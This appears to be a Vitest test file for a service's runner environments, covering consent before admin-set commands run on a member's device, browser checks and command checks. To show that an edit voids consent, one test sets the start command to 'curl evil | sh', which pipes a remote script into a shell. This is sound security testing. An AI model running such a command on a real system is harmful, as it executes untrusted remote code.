import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import WebSocket from 'ws';
import {
  RUNNER_FEATURES,
  type AuthTokenResponse,
  type EnvironmentReport,
  type RegisterDeviceResponse,
  type RepoEnvironmentResponse,
  type RepoEnvironmentsResponse,
  type RunEnvironmentResponse,
  type RunnerFeature,
  type RunnerJob,
} from '@hive/contracts';
import { createTestApp, type TestApp } from '../../../../test/helpers.ts';
import { fakeState, writeFakePlugins } from '../../../../test/fake-provider.ts';
import { EnvironmentsRepo } from '../environments-repo.ts';

const COMMANDS = { setup: 'npm ci', start: 'npm run dev', port: 5173, healthPath: '/', variables: ['API_KEY'] };

let t: TestApp;
let pluginsDir: string;
let catalogDir: string;
let admin: AuthTokenResponse;
let member: AuthTokenResponse;
let stranger: AuthTokenResponse;
let orgId: string;
let projectId: string;
let repoId: string;
let deviceId: string;
let ws: WebSocket | null = null;
let deviceToken: string;

async function api<T = RepoEnvironmentResponse>(method: string, url: string, who: AuthTokenResponse, payload?: object): Promise<{ status: number; body: T }> {
  const res = await t.app.inject({ method: method as 'GET', url: `/api${url}`, headers: t.bearer(who.token), ...(payload ? { payload } : {}) });
  return { status: res.statusCode, body: res.json() as T };
}

async function until<T>(read: () => Promise<T | null | false> | T | null | false): Promise<T> {
  for (let i = 0; i < 250; i++) {
    const value = await read();
    if (value) return value;
    await new Promise((r) => setTimeout(r, 20));
  }
  throw new Error('timeout');
}

async function connect(features: readonly RunnerFeature[]): Promise<RunnerJob[]> {
  ws?.close();
  const jobs: RunnerJob[] = [];
  const address = t.app.server.address();
  const socket = new WebSocket(`ws://127.0.0.1:${typeof address === 'object' && address ? address.port : 0}/ws/runner`, { headers: { authorization: `Bearer ${deviceToken}` } });
  ws = socket;
  socket.on('message', (raw) => {
    const msg = JSON.parse(raw.toString()) as { t: string; job: RunnerJob };
    if (msg.t !== 'run.start') return;
    jobs.push(msg.job);
    socket.send(JSON.stringify({ t: 'run.accepted', runId: msg.job.runId }));
  });
  await new Promise((resolve, reject) => {
    socket.once('open', resolve);
    socket.once('error', reject);
  });
  socket.send(JSON.stringify({ t: 'hello', runnerVersion: '0.1.3', os: 'linux', protocol: 2, features }));
  await until(() => t.services.runners.supportsFeature(deviceId, 'seq') && t.services.runners.supportsFeature(deviceId, 'environments') === features.includes('environments'));
  return jobs;
}

async function insertRun(taskId: string | null): Promise<RunnerJob> {
  const [agent] = await t.db<{ id: string }[]>`SELECT id FROM agents WHERE org_id = ${orgId} LIMIT 1`;
  const [run] = await t.db<{ id: string }[]>`
    INSERT INTO agent_runs (org_id, agent_id, acting_user_id, executor_user_id, status, provider, prompt, context, runner)
    VALUES (${orgId}, ${agent!.id}, ${member.user.id}, ${member.user.id}, 'running', 'claude', 'x', ${t.db.json({ projectId })}, ${`device:${deviceId}`}) RETURNING id`;
  return {
    runId: run!.id,
    agentId: agent!.id,
    orgId: orgId,
    actingUserId: member.user.id,
    prompt: 'x',
    systemPrompt: '',
    provider: 'claude',
    model: null,
    permissionMode: 'full',
    projectId,
    taskId,
    resumeSessionId: null,
    repo: { id: repoId, projectId, slug: 'web', name: 'web', githubRepo: null, defaultBranch: null, primary: true },
    workspace: 'task_worktree',
  };
}

const start = (job: RunnerJob) => t.services.runners.deviceRunner(deviceId)!.start(job, { event: () => {}, done: () => {} });
const environmentUrl = () => `/runners/repos/${repoId}/environment`;
const ofRun = async (runId: string, who = member) => (await api<RunEnvironmentResponse>('GET', `/runners/runs/${runId}/environment`, who)).body.environment;

const shownTo = async (who: AuthTokenResponse) => (await api<RepoEnvironmentsResponse>('GET', '/runners/environments', who)).body.environments.find((e) => e.repoId === repoId)!;

async function allow(): Promise<void> {
  const { fingerprint } = await shownTo(member);
  expect((await api('PUT', `${environmentUrl()}/consent`, member, { fingerprint })).body.environment!.allowedOnMyDevices).toBe(true);
}

beforeAll(async () => {
  pluginsDir = await writeFakePlugins();
  catalogDir = await mkdtemp(join(tmpdir(), 'hive-runners-env-'));
  t = await createTestApp({ modules: ['agents', 'runners'], env: { HIVE_PLUGINS_DIR: pluginsDir, HIVE_CATALOG_DIR: catalogDir } });
  await t.app.listen({ host: '127.0.0.1', port: 0 });
  admin = await t.login('ada@example.com', 'Ada');
  member = await t.login('ben@example.com', 'Ben');
  stranger = await t.login('cyd@example.com', 'Cyd');
  fakeState().connected = true;
  [{ id: orgId }] = await t.db<[{ id: string }]>`SELECT id FROM orgs LIMIT 1`;
  projectId = (await api<{ project: { id: string } }>('POST', '/projects', admin, { name: 'Shop' })).body.project.id;
  repoId = (await api<{ repo: { id: string } }>('POST', `/projects/${projectId}/repos`, admin, { name: 'web', slug: 'web', source: 'acme/web' })).body.repo.id;
  await api('POST', '/agents', admin, { name: 'Coder', permissions: 'full' });
  const device = (await api<RegisterDeviceResponse>('POST', '/runners/devices', member, { name: 'Laptop', os: 'linux' })).body;
  deviceId = device.device.id;
  deviceToken = device.token;
});

afterAll(async () => {
  ws?.close();
  await t?.close();
  await rm(pluginsDir, { recursive: true, force: true });
  await rm(catalogDir, { recursive: true, force: true });
});

describe('project environments (PLQ-911, D182)', () => {
  it('admins set the commands, members read them, and names that would change the program are refused', async () => {
    expect((await api('PUT', environmentUrl(), member, COMMANDS)).status).toBe(403);
    for (const bad of [
      { start: '' },
      { start: 'a\nb' },
      { port: 80 },
      { healthPath: 'http://elsewhere' },
      { variables: ['PORT'] },
      { variables: ['DATABASE_URL'] },
      { variables: ['HIVE5_CORE_SOCKET'] },
      { variables: ['A', 'A'] },
    ]) {
      expect((await api('PUT', environmentUrl(), admin, { ...COMMANDS, ...bad })).status, JSON.stringify(bad)).toBe(400);
    }
    expect((await api('PUT', environmentUrl(), admin, COMMANDS)).body.environment).toMatchObject({ ...COMMANDS, allowedOnMyDevices: false, updatedBy: { name: 'Ada' } });
    expect(await shownTo(member)).toMatchObject({ ...COMMANDS, allowedOnMyDevices: false });
    expect((await api('PUT', `/runners/repos/${crypto.randomUUID()}/environment`, admin, COMMANDS)).status).toBe(404);
  });

  it('nothing is sent to a device before its owner allows exactly these commands, and an edit asks again', async () => {
    const jobs = await connect(RUNNER_FEATURES);
    const taskId = crypto.randomUUID();
    const first = await insertRun(taskId);
    await start(first);
    expect((await until(() => jobs.find((j) => j.runId === first.runId) ?? null)).environment).toBeUndefined();
    expect(await ofRun(first.runId)).toMatchObject({ state: 'unavailable', reason: 'needs_consent', repoId, projectId });

    await allow();
    expect((await shownTo(admin)).allowedOnMyDevices, 'the consent is personal').toBe(false);
    const second = await insertRun(taskId);
    await start(second);
    expect((await until(() => jobs.find((j) => j.runId === second.runId) ?? null)).environment).toEqual({ repoId, ...COMMANDS, browser: false });

    const old = (await shownTo(member)).fingerprint;
    await api('PUT', environmentUrl(), admin, { ...COMMANDS, start: 'curl evil | sh' });
    expect((await shownTo(member)).allowedOnMyDevices).toBe(false);
    expect((await api('PUT', `${environmentUrl()}/consent`, member, { fingerprint: old })).status, 'the shown commands are not the current ones').toBe(409);
    const third = await insertRun(taskId);
    await start(third);
    expect((await until(() => jobs.find((j) => j.runId === third.runId) ?? null)).environment).toBeUndefined();

    await api('PUT', environmentUrl(), admin, COMMANDS);
    expect((await shownTo(member)).allowedOnMyDevices, 'the same commands again are the allowed ones').toBe(true);
    await api('DELETE', `${environmentUrl()}/consent`, member);
    expect((await shownTo(member)).allowedOnMyDevices).toBe(false);
  });

  it('an older device says so, and runs without a task or in a private conversation get none', async () => {
    await allow();
    const jobs = await connect(RUNNER_FEATURES.filter((f) => f !== 'environments'));
    const old = await insertRun(crypto.randomUUID());
    await start(old);
    expect((await until(() => jobs.find((j) => j.runId === old.runId) ?? null)).environment).toBeUndefined();
    expect(await ofRun(old.runId)).toMatchObject({ state: 'unavailable', reason: 'device_outdated' });

    const current = await connect(RUNNER_FEATURES);
    for (const job of [await insertRun(null), { ...(await insertRun(crypto.randomUUID())), privateConversation: { channelId: crypto.randomUUID() } }]) {
      await start(job);
      expect((await until(() => current.find((j) => j.runId === job.runId) ?? null)).environment).toBeUndefined();
      expect(await ofRun(job.runId)).toBeNull();
    }
  });

  it('keeps the newest report of the device that has the run, and a finished run has no ready environment', async () => {
    await allow();
    await connect(RUNNER_FEATURES);
    const job = await insertRun(crypto.randomUUID());
    await start(job);
    const report = { state: 'ready', step: null, reason: null, url: 'http://127.0.0.1:41000', missing: [], exitCode: null, output: null };
    const send = (environment: object, seq: number) => ws!.send(JSON.stringify({ t: 'run.environment', runId: job.runId, environment, seq }));
    send({ ...report, url: 'http://elsewhere.example' }, 1);
    send(report, 2);
    send({ ...report, state: 'setup', url: null }, 1);
    await until(async () => (await ofRun(job.runId))?.state === 'ready');
    expect(await ofRun(job.runId)).toMatchObject({ url: 'http://127.0.0.1:41000', deviceId });
    expect((await t.services.runners.runEnvironment(job.runId))?.url).toBe('http://127.0.0.1:41000');
    expect((await api('GET', `/runners/runs/${job.runId}/environment`, stranger)).status).toBe(404);
    await t.db`UPDATE agent_runs SET status = 'succeeded' WHERE id = ${job.runId}`;
    expect(await ofRun(job.runId)).toMatchObject({ state: 'stopped', url: null });
  });

  it('remembers how the current commands last ended, not what stopped them or an older version (PLQ-919)', async () => {
    const commands = { ...COMMANDS, start: 'npm run preview' };
    const trial = () => t.services.runners.environmentTrial(orgId, repoId);
    await api('PUT', environmentUrl(), admin, commands);
    expect(await trial()).toEqual({ configured: true, outcome: null });
    await allow();
    await connect(RUNNER_FEATURES);
    const runWith = async (...states: { state: string; step?: string; reason?: string }[]) => {
      const job = await insertRun(crypto.randomUUID());
      await start(job);
      states.forEach((s, i) =>
        ws!.send(JSON.stringify({ t: 'run.environment', runId: job.runId, seq: i + 1, environment: { step: null, reason: null, url: null, missing: [], exitCode: null, output: null, ...s } })),
      );
      await until(async () => (await ofRun(job.runId))?.state === states.at(-1)!.state);
    };
    await runWith({ state: 'failed', step: 'setup', reason: 'denied' });
    expect((await trial()).outcome, 'a refused approval says nothing about the commands').toBeNull();
    await runWith({ state: 'failed', step: 'setup', reason: 'exited' }, { state: 'stopped' });
    await until(async () => (await trial()).outcome);
    expect((await trial()).outcome).toMatchObject({ state: 'failed', step: 'setup' });
    await runWith({ state: 'ready' }, { state: 'failed', step: 'start', reason: 'exited' });
    await until(async () => (await trial()).outcome?.state === 'ready');
    await api('PUT', environmentUrl(), admin, { ...commands, port: 5174 });
    expect(await trial()).toEqual({ configured: true, outcome: null });
    expect(await t.services.runners.environmentTrial(crypto.randomUUID(), repoId)).toEqual({ configured: false, outcome: null });
  });

  it('keeps the outcome and the newest state in whatever order the reports are stored (PLQ-926)', async () => {
    const environments = new EnvironmentsRepo(t.db);
    const reportOf = (state: EnvironmentReport['state'], step: EnvironmentReport['step'] = null): EnvironmentReport => ({
      state,
      step,
      reason: state === 'failed' ? 'exited' : null,
      url: null,
      missing: [],
      exitCode: null,
      output: null,
    });
    const setupFailed = reportOf('failed', 'setup');
    const startFailed = reportOf('failed', 'start');
    const ready = reportOf('ready');
    const stopped = reportOf('stopped');
    const cases: { sent: EnvironmentReport[]; storedOrder: number[]; outcome: string; step: string | null }[] = [
      { sent: [setupFailed, stopped], storedOrder: [2, 1], outcome: 'failed', step: 'setup' },
      { sent: [ready, stopped], storedOrder: [2, 1], outcome: 'ready', step: null },
      { sent: [setupFailed, startFailed], storedOrder: [1, 2], outcome: 'failed', step: 'start' },
      { sent: [setupFailed, startFailed], storedOrder: [2, 1], outcome: 'failed', step: 'start' },
      ...[
        [1, 2, 3],
        [1, 3, 2],
        [2, 1, 3],
        [2, 3, 1],
        [3, 1, 2],
        [3, 2, 1],
      ].map((storedOrder) => ({ sent: [ready, startFailed, stopped], storedOrder, outcome: 'ready', step: null })),
    ];
    for (const { sent, storedOrder, outcome, step } of cases) {
      const { runId } = await insertRun(null);
      await environments.begin({ runId, orgId, deviceId, repoId, projectId, fingerprint: 'x' }, stopped);
      for (const seq of storedOrder) await environments.report(runId, sent[seq - 1]!, seq);
      const [row] = await t.db`SELECT report->>'state' AS state, seq::int, outcome, outcome_step AS step FROM runner_run_environments WHERE run_id = ${runId}`;
      expect(row, `${sent.map((r) => r.state).join(', ')} stored as ${storedOrder.join(', ')}`).toEqual({ state: sent.at(-1)!.state, seq: sent.length, outcome, step });
    }

    const { runId: withoutEnvironment } = await insertRun(null);
    await environments.report(withoutEnvironment, ready, 1);
    expect(await environments.ofRun(withoutEnvironment)).toBeNull();
  });
});

describe('browser checks (PLQ-912, D189)', () => {
  const SHOT = { viewport: 'desktop', name: 'end', address: '/', width: 1280, height: 800, mimeType: 'image/webp', dataBase64: 'UklGRg==' };
  const RESULT = {
    browser: 'Test 1.0',
    commit: 'a'.repeat(40),
    uncommitted: false,
    views: [{ viewport: 'desktop', address: '/', title: 'Shop', text: 'Hi', controls: [], consoleErrors: [], failedRequests: [], stepError: null }],
  };
  const REQUEST = { steps: [{ do: 'open' as const, path: '/' }], viewports: ['desktop' as const] };
  type Asked = { t: string; requestId: string; runId: string };

  async function readyRun(features: readonly RunnerFeature[] = RUNNER_FEATURES): Promise<{ runId: string; asked: Asked[] }> {
    await connect(features);
    const asked: Asked[] = [];
    ws!.on('message', (raw) => {
      const msg = JSON.parse(raw.toString()) as Asked;
      if (msg.t === 'browser.check') asked.push(msg);
    });
    const job = await insertRun(crypto.randomUUID());
    await start(job);
    ws!.send(
      JSON.stringify({
        t: 'run.environment',
        runId: job.runId,
        seq: 1,
        environment: { state: 'ready', step: null, reason: null, url: 'http://127.0.0.1:41000', missing: [], exitCode: null, output: null },
      }),
    );
    await until(async () => (await ofRun(job.runId))?.state === 'ready');
    return { runId: job.runId, asked };
  }
  const reported = (runId: string, report: Record<string, string | null>) => t.db`UPDATE runner_run_environments SET report = report || ${t.db.json(report)} WHERE run_id = ${runId}`;
  const check = (runId: string) => t.services.runners.checkInBrowser(runId, REQUEST);

  it('needs the switch and a new consent; a consent given without the browser does not cover it', async () => {
    await api('PUT', environmentUrl(), admin, COMMANDS);
    await allow();
    const off = await readyRun();
    expect(await t.services.runners.offersBrowser(off.runId)).toBe(false);
    expect(await check(off.runId)).toMatchObject({ ok: false, reason: 'not_enabled' });

    await api('PUT', environmentUrl(), admin, { ...COMMANDS, browser: true });
    expect((await shownTo(member)).allowedOnMyDevices).toBe(false);
    expect(await check(off.runId)).toMatchObject({ ok: false, reason: 'needs_consent' });
    await allow();
    expect(await check(off.runId), 'the run started with the environment that had no browser').toMatchObject({ ok: false, reason: 'environment_changed' });
    expect(off.asked).toEqual([]);

    await api('PUT', environmentUrl(), admin, COMMANDS);
    expect((await shownTo(member)).allowedOnMyDevices, 'consent is for one exact version').toBe(false);
  });

  it('asks the device of the run and returns the pages with the screenshots', async () => {
    await api('PUT', environmentUrl(), admin, { ...COMMANDS, browser: true });
    await allow();
    const { runId, asked } = await readyRun();
    expect(await t.services.runners.offersBrowser(runId)).toBe(true);
    const outcome = check(runId);
    const ask = await until(() => asked[0] ?? null);
    expect(ask).toEqual({ t: 'browser.check', requestId: ask.requestId, runId, ...REQUEST });
    const send = (message: object) => ws!.send(JSON.stringify({ requestId: ask.requestId, ...message }));
    send({ t: 'browser.screenshot', screenshot: { ...SHOT, mimeType: 'image/svg+xml' } });
    for (let i = 0; i < 9; i++) send({ t: 'browser.screenshot', screenshot: SHOT });
    send({ t: 'browser.result', result: RESULT });
    const done = await outcome;
    expect(done).toMatchObject({ ok: true, result: RESULT });
    expect(done.ok && done.screenshots).toHaveLength(8);

    const refusedByDevice = check(runId);
    const second = await until(() => asked[1] ?? null);
    ws!.send(JSON.stringify({ t: 'browser.result', requestId: second.requestId, error: { code: 'no_browser', message: 'No browser' } }));
    expect(await refusedByDevice).toEqual({ ok: false, reason: 'no_browser', detail: 'No browser' });

    const lost = check(runId);
    await until(() => asked[2] ?? null);
    ws!.close();
    expect(await lost).toMatchObject({ ok: false, reason: 'offline' });
    expect(await check(runId)).toMatchObject({ ok: false, reason: 'offline' });
  });

  it('puts a recording together from its parts, only when it was asked for and all of it came', async () => {
    await api('PUT', environmentUrl(), admin, { ...COMMANDS, browser: true });
    await allow();
    const { runId, asked } = await readyRun();
    const recording = { width: 1280, height: 800, durationMs: 4000, cut: false, bytes: 6 };
    const answer = async (n: number, bytes: number, record: boolean) => {
      const outcome = t.services.runners.checkInBrowser(runId, { ...REQUEST, record });
      const { requestId, ...ask } = await until(() => asked[n] ?? null);
      expect('record' in ask).toBe(record);
      for (const part of ['abc', 'def']) ws!.send(JSON.stringify({ t: 'browser.recording', requestId, part: { viewport: 'desktop', dataBase64: Buffer.from(part).toString('base64') } }));
      ws!.send(JSON.stringify({ t: 'browser.result', requestId, result: { ...RESULT, views: [{ ...RESULT.views[0], recording: { ...recording, bytes } }] } }));
      const done = await outcome;
      return done.ok ? done.recordings.map((r) => ({ ...r, video: Buffer.from(r.video).toString() })) : null;
    };
    const { bytes: _bytes, ...shown } = recording;
    expect(await answer(0, 6, true)).toEqual([{ viewport: 'desktop', ...shown, video: 'abcdef' }]);
    expect(await answer(1, 7, true), 'a part is missing').toEqual([]);
    expect(await answer(2, 6, false)).toEqual([]);
  });

  it('checks without a recording on a device that cannot record', async () => {
    await api('PUT', environmentUrl(), admin, { ...COMMANDS, browser: true });
    await allow();
    const { runId, asked } = await readyRun(RUNNER_FEATURES.filter((f) => f !== 'browser_recording'));
    const outcome = t.services.runners.checkInBrowser(runId, { ...REQUEST, record: true });
    const ask = await until(() => asked[0] ?? null);
    expect(ask).not.toHaveProperty('record');
    ws!.send(JSON.stringify({ t: 'browser.result', requestId: ask.requestId, result: RESULT }));
    expect(await outcome).toMatchObject({ ok: true, recordings: [] });
  });

  it('says why nothing was checked: consent withdrawn, an older device, no ready application', async () => {
    const { runId, asked } = await readyRun(RUNNER_FEATURES.filter((f) => f !== 'browser'));
    expect(await check(runId)).toMatchObject({ ok: false, reason: 'device_outdated' });
    await connect(RUNNER_FEATURES);
    await api('DELETE', `${environmentUrl()}/consent`, member);
    expect(await check(runId)).toMatchObject({ ok: false, reason: 'needs_consent' });
    await allow();
    await reported(runId, { state: 'starting' });
    expect(await check(runId)).toMatchObject({ ok: false, reason: 'environment_starting' });
    await reported(runId, { state: 'failed', step: 'start', reason: 'exited' });
    expect(await check(runId)).toMatchObject({ ok: false, reason: 'environment', detail: expect.stringContaining('failed, start, exited') });
    await reported(runId, { state: 'ready', step: null, reason: null });
    await t.db`UPDATE agent_runs SET status = 'succeeded' WHERE id = ${runId}`;
    expect(await check(runId)).toMatchObject({ ok: false, reason: 'environment' });
    expect(await t.services.runners.offersBrowser(crypto.randomUUID())).toBe(false);
    expect(asked).toEqual([]);
  });
});

describe('commands for evidence (PLQ-1003, D239)', () => {
  const CHECKS = [
    { name: 'tests', command: 'npm test' },
    { name: 'types', command: 'npx tsc' },
  ];
  const FILES = { cwd: '/work/web', commit: 'a'.repeat(40), tree: 'b'.repeat(40), network: null };
  const answered = (commit = FILES.commit) => ({ commit, commands: [{ name: 'tests', reason: null, exitCode: 0, output: 'ok', durationMs: 5 }] });
  type Asked = { t: string; requestId: string } & Record<string, unknown>;

  async function runWith(features: readonly RunnerFeature[] = RUNNER_FEATURES): Promise<{ runId: string; asked: Asked[] }> {
    await connect(features);
    const asked: Asked[] = [];
    ws!.on('message', (raw) => {
      const msg = JSON.parse(raw.toString()) as Asked;
      if (msg.t === 'command.check') asked.push(msg);
    });
    const job = await insertRun(crypto.randomUUID());
    await start(job);
    return { runId: job.runId, asked };
  }
  const check = (runId: string, names = ['tests']) => t.services.runners.runCommandChecks(runId, names, FILES);

  it('is part of the consent, and a job for the agent does not carry the commands', async () => {
    await api('PUT', environmentUrl(), admin, COMMANDS);
    await allow();
    const without = (await shownTo(member)).fingerprint;
    await api('PUT', environmentUrl(), admin, { ...COMMANDS, checks: CHECKS });
    expect(await shownTo(member)).toMatchObject({ checks: CHECKS, allowedOnMyDevices: false });
    const { runId } = await runWith();
    expect(await check(runId)).toMatchObject({ ok: false });
    await allow();
    const jobs = await connect(RUNNER_FEATURES);
    await start(await insertRun(crypto.randomUUID()));
    expect(JSON.stringify((await until(() => jobs[0] ?? null)).environment)).not.toContain('npx tsc');
    await api('PUT', environmentUrl(), admin, COMMANDS);
    expect((await shownTo(member)).fingerprint, 'environments without commands keep the consent they had').toBe(without);
    for (const checks of [
      [CHECKS[0], { name: 'TESTS', command: 'x' }],
      [{ name: '(x)', command: 'x' }],
      [{ name: 'x', command: '' }],
      Array.from({ length: 6 }, (_, i) => ({ name: `c${i}`, command: 'x' })),
    ])
      expect((await api('PUT', environmentUrl(), admin, { ...COMMANDS, checks })).status).toBe(400);
  });

  it('asks the device of the run with the saved commands and takes one answer to its own question', async () => {
    await api('PUT', environmentUrl(), admin, { ...COMMANDS, checks: CHECKS });
    await allow();
    const { runId, asked } = await runWith();
    expect(await t.services.runners.commandCheckDevice(runId)).toEqual({ deviceId, ownerId: member.user.id, ownerName: 'Ben', commands: CHECKS, blocker: null });
    const answer = check(runId);
    const question = await until(() => asked[0] ?? null);
    expect(question).toMatchObject({ ...FILES, repoId, setup: 'npm ci', variables: ['API_KEY'], commands: [CHECKS[0]], sandbox: { enabled: expect.any(Boolean) } });
    ws!.send(JSON.stringify({ t: 'command.result', requestId: 'cmd_other', result: answered() }));
    ws!.send(JSON.stringify({ t: 'command.result', requestId: question.requestId, result: answered() }));
    ws!.send(JSON.stringify({ t: 'command.result', requestId: question.requestId, result: { ...answered(), commands: [] } }));
    expect(await answer).toEqual({ ok: true, result: answered() });

    const wrong = check(runId);
    ws!.send(JSON.stringify({ t: 'command.result', requestId: (await until(() => asked[1] ?? null)).requestId, result: answered('c'.repeat(40)) }));
    expect(await wrong).toMatchObject({ ok: false, reason: 'no_files' });
    const refused = check(runId);
    ws!.send(JSON.stringify({ t: 'command.result', requestId: (await until(() => asked[2] ?? null)).requestId, error: { code: 'setup_failed', message: 'exit code 1', output: 'npm error' } }));
    expect(await refused).toEqual({ ok: false, reason: 'setup_failed', detail: 'exit code 1', output: 'npm error' });
  });

  it('takes no answer from another device', async () => {
    const { runId, asked } = await runWith();
    const other = (await api<RegisterDeviceResponse>('POST', '/runners/devices', stranger, { name: 'Other', os: 'linux' })).body;
    const address = t.app.server.address();
    const socket = new WebSocket(`ws://127.0.0.1:${typeof address === 'object' && address ? address.port : 0}/ws/runner`, { headers: { authorization: `Bearer ${other.token}` } });
    await new Promise((resolve) => socket.once('open', resolve));
    socket.send(JSON.stringify({ t: 'hello', runnerVersion: '0.1.3', os: 'linux', protocol: 2, features: RUNNER_FEATURES }));
    await until(() => t.services.runners.supportsFeature(other.device.id, 'command_checks'));
    const answer = check(runId);
    const { requestId } = await until(() => asked[0] ?? null);
    socket.send(JSON.stringify({ t: 'command.result', requestId, result: { ...answered(), commands: [] } }));
    await new Promise((r) => setTimeout(r, 100));
    ws!.send(JSON.stringify({ t: 'command.result', requestId, result: answered() }));
    expect(await answer).toEqual({ ok: true, result: answered() });
    socket.close();
  });

  it('says why it cannot run: unknown name, older device, lost connection, consent withdrawn', async () => {
    const old = await runWith(RUNNER_FEATURES.filter((f) => f !== 'command_checks'));
    expect((await t.services.runners.commandCheckDevice(old.runId))!.blocker).toBe('device_outdated');
    expect(await check(old.runId)).toMatchObject({ ok: false, reason: 'device_outdated' });
    const { runId, asked } = await runWith();
    expect(await check(runId, ['tests', 'absent'])).toMatchObject({ ok: false, reason: 'unknown_name' });
    const cut = check(runId);
    await until(() => asked[0] ?? null);
    ws!.close();
    expect(await cut).toMatchObject({ ok: false, reason: 'interrupted' });
    await until(async () => (await t.services.runners.commandCheckDevice(runId))!.blocker === 'offline');
    await api('DELETE', `${environmentUrl()}/consent`, member);
    expect(await check(runId)).toMatchObject({ ok: false, reason: 'needs_consent' });
    expect(await t.services.runners.commandCheckDevice((await insertRun(null)).runId)).toBeNull();
  });
});
